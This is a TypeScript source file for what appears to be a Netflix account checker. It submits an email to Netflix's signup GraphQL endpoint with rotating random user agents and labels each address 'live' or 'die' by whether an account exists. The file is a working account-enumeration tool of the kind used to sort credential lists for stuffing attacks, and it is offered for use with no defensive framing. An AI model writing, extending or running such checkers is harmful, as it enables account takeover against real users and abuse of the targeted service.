import axios from 'axios';
import { wrapper } from 'axios-cookiejar-support';
import { CookieJar } from 'tough-cookie';
import { randomUserAgent } from '../checkers/utils';

export async function checkNetflix(email: string, password: string): Promise<{ status: 'live' | 'die' | 'error'; details?: any; message?: string }> {
  const jar = new CookieJar();
  const client = wrapper(axios.create({ jar }));

  try {
    // 1. Get cookies
    await client.get('https://www.netflix.com/br/', {
      headers: {
        'User-Agent': randomUserAgent(),
      },
      timeout: 10000
    });

    const cookies = await jar.getCookies('https://www.netflix.com');
    const flwssn = cookies.find(c => c.key === 'flwssn')?.value;

    if (!flwssn) {
      return { status: 'error', message: 'Cookie flwssn not found' };
    }

    // 2. Check email via GraphQL
    const payload = {
      operationName: "CLCSWebInitSignup",
      variables: {
        inputUserJourneyNode: "WELCOME",
        locale: "pt-BR",
        inputFields: [
          { name: "flwssn", value: { stringValue: flwssn } },
          { name: "email", value: { stringValue: email } }
        ]
      },
      extensions: {
        persistedQuery: {
          id: "216994f2-8e63-4f2c-ba59-fc2e396e906d",
          version: 102
        }
      }
    };

    const response = await client.post('https://web.prod.cloud.netflix.com/graphql', payload, {
      headers: {
        'Content-Type': 'application/json',
        'Origin': 'https://www.netflix.com',
        'Referer': 'https://www.netflix.com/br/',
        'User-Agent': randomUserAgent(),
      },
      timeout: 10000
    });

    const data = response.data;
    const clcsData = data?.data?.clcsWebInitSignup;

    if (!clcsData) {
      return { status: 'die', message: 'No data returned' };
    }

    const location = clcsData.location;
    if (location === 'LOGIN') {
      return { status: 'live', message: 'Account exists (Login)' };
    } else if (['PAYMENT', 'BILLING', 'MEMBERSHIP', 'PLAN_SELECTION', 'SIGNUP', 'SIGN_UP'].includes(location)) {
      return { status: 'live', message: `Custom: ${location}` };
    }

    return { status: 'die', message: `Location: ${location || 'Unknown'}` };

  } catch (error: any) {
    return { status: 'error', message: error.message };
  }
}
